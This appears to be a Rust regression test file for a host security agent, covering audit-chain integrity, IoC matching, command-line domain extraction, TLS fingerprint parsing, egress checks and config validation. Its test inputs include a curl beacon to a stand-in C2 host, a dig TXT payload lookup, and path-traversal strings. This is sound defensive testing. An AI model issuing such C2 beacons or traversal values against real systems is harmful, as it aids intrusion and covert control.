//! Wave 4 RASA regression tests covering audit-chain, remote-control,
//! IoC engine, DPI, egress preflight, and config validation invariants.

use warden::audit_chain::{verify_chain, AuditChain, VerifiableRecord};
use warden::config::Config;
use warden::detect::{Finding, FindingType, ProcessInfo, Severity};
use warden::dpi_meta::{extract_domains_from_cmdline, parse_tls_client_hello};
use warden::egress::{EgressHook, EgressRuntime};
use warden::ioc_engine::{IocEngine, IocMeta};
use warden::remote_control::validate_cgroup_target;

fn test_meta(feed: &str) -> IocMeta {
    IocMeta {
        feed: feed.to_string(),
        threat_actor: "apt-test".to_string(),
        mitre_technique: "T1071".to_string(),
        severity: Severity::High,
        source_path: None,
        feed_sha256: None,
        loaded_at_epoch: 0,
        expires_at_epoch: None,
    }
}

fn mk_finding(ts: u64, summary: &str) -> Finding {
    Finding {
        event_type: FindingType::ProcessCreation,
        severity: Severity::High,
        summary: summary.to_string(),
        source_ts_ns: ts,
        process: ProcessInfo {
            pid: 42,
            ppid: 1,
            uid: 0,
            comm: "sh".to_string(),
            exe: Some("/bin/sh".to_string()),
            cmdline: None,
            cgroup: None,
            starttime: Some(10),
        },
        target_pid: None,
        wants_kill: false,
        detail: serde_json::json!({}),
    }
}

#[test]
fn rasa_wave4_audit_chain_rejects_preimage_version_downgrade() {
    let mut chain = AuditChain::new();
    let f1 = mk_finding(100, "first");
    let f2 = mk_finding(200, "second");
    let seal1 = chain.seal_finding(&f1);
    let seal2 = chain.seal_finding(&f2);

    let mut rec1 = VerifiableRecord {
        seal: seal1,
        ts_ns: f1.source_ts_ns,
        event_type: f1.event_type.as_str().to_string(),
        severity: f1.severity.as_str().to_string(),
        pid: f1.process.pid,
        ppid: f1.process.ppid,
        uid: f1.process.uid,
        comm: f1.process.comm.clone(),
        exe: f1.process.exe.clone(),
        cmdline: f1.process.cmdline.clone(),
        cgroup: f1.process.cgroup.clone(),
        starttime: f1.process.starttime,
        wants_kill: f1.wants_kill,
        target_pid: f1.target_pid,
        summary: f1.summary.clone(),
        detail_hash: "44136fa355b3678a1146ad16f7e8649e94fb4fc21fe77e8310c060f61caaff8a".to_string(),
    };
    let mut rec2 = rec1.clone();
    rec2.seal = seal2;
    rec2.ts_ns = f2.source_ts_ns;
    rec2.summary = f2.summary.clone();
    rec1.seal.preimage_version = 2;
    rec2.seal.preimage_version = 1;

    let err = verify_chain(&[rec1, rec2], None).unwrap_err();
    assert!(
        err.contains("preimage_version downgrade"),
        "unexpected error: {err}"
    );
}

#[test]
fn rasa_wave4_remote_control_cgroup_validation_rejects_traversal() {
    assert!(validate_cgroup_target("../system.slice", Some("user.slice/foo")).is_err());
    assert!(validate_cgroup_target("system.slice/foo/../bar", Some("user.slice/foo")).is_err());
    assert!(validate_cgroup_target("user.slice", Some("user.slice/foo")).is_err());
    assert_eq!(
        validate_cgroup_target("/user.slice/bar/", Some("user.slice/foo")).unwrap(),
        "user.slice/bar"
    );
}

#[test]
fn rasa_wave4_ioc_engine_strips_wildcard_and_deduplicates_cidrs() {
    let mut eng = IocEngine::new();
    eng.add_domain("*.Evil.Example.COM.", test_meta("feed-a"));
    assert!(eng.match_domain("sub.evil.example.com").is_some());

    assert!(eng.add_cidr("198.51.100.42/24", test_meta("feed-1")));
    assert!(eng.add_cidr("198.51.100.99/24", test_meta("feed-2")));
    let m = eng.match_ip("198.51.100.1").unwrap();
    assert_eq!(m.feed, "feed-2");
}

#[test]
fn rasa_wave4_dpi_extracts_domains_from_flags_and_dns_tools() {
    let domains =
        extract_domains_from_cmdline("curl --url=HTTPS://C2.Example.ORG:8443/beacon?id=1#frag");
    assert_eq!(domains, vec!["c2.example.org"]);

    let dig_domains = extract_domains_from_cmdline("dig +short @1.1.1.1 TXT payload.evil.net");
    assert_eq!(dig_domains, vec!["payload.evil.net"]);
}

#[test]
fn rasa_wave4_dpi_tls_sni_validates_list_len_and_non_ascii_alpn() {
    let mut hs = Vec::new();
    hs.extend_from_slice(&[0x01, 0x00, 0x00, 0x00]);
    hs.extend_from_slice(&[0x03, 0x03]);
    hs.extend_from_slice(&[0x11; 32]);
    hs.push(0x00);
    hs.extend_from_slice(&[0x00, 0x02, 0x13, 0x01]);
    hs.extend_from_slice(&[0x01, 0x00]);

    let mut exts = Vec::new();
    exts.extend_from_slice(&[0x00, 0x00, 0x00, 0x08]);
    exts.extend_from_slice(&[0x00, 0x01, 0x00, 0x00, 0x03, b'a', b'.', b'b']);
    exts.extend_from_slice(&[0x00, 0x10, 0x00, 0x05]);
    exts.extend_from_slice(&[0x00, 0x03, 0x02, b'$', b'!']);

    hs.extend_from_slice(&(exts.len() as u16).to_be_bytes());
    hs.extend_from_slice(&exts);
    let hs_len = hs.len() - 4;
    hs[1] = ((hs_len >> 16) & 0xff) as u8;
    hs[2] = ((hs_len >> 8) & 0xff) as u8;
    hs[3] = (hs_len & 0xff) as u8;

    let mut rec = Vec::new();
    rec.extend_from_slice(&[0x16, 0x03, 0x01]);
    rec.extend_from_slice(&(hs.len() as u16).to_be_bytes());
    rec.extend_from_slice(&hs);

    let meta = parse_tls_client_hello(&rec).expect("valid ClientHello");
    assert_eq!(meta.sni, None, "invalid SNI list_len must not extract SNI");
    assert!(
        meta.ja4.contains("24_"),
        "non-alphanumeric ALPN should be hex-encoded in JA4 (0x24): {}",
        meta.ja4
    );
}

#[test]
fn rasa_wave4_egress_preflight_requires_armed_flag() {
    let mut shadow = EgressRuntime::new(true, false);
    shadow.hooks.mark(EgressHook::Connect4);
    shadow.hooks.mark(EgressHook::Connect6);
    shadow.hooks.mark(EgressHook::Sendmsg4);
    shadow.hooks.mark(EgressHook::Sendmsg6);
    assert!(
        !shadow.preflight().kernel_deny_program,
        "shadow mode (armed=false) must never report kernel_deny_program=true"
    );

    let mut armed = EgressRuntime::new(true, true);
    armed.hooks = shadow.hooks;
    assert!(armed.preflight().kernel_deny_program);
}

#[test]
fn rasa_wave4_heartbeat_seq_file_rejects_relative_and_traversal() {
    let bad = r#"
[heartbeat]
url = "http://127.0.0.1:9999/hb"
seq_file = "relative/../hb.seq"
"#;
    let p = std::env::temp_dir().join(format!("warden_wave4_hb_test_{}.toml", std::process::id()));
    std::fs::write(&p, bad).unwrap();
    let res = Config::load(&p);
    let _ = std::fs::remove_file(&p);
    assert!(res.is_err());
}
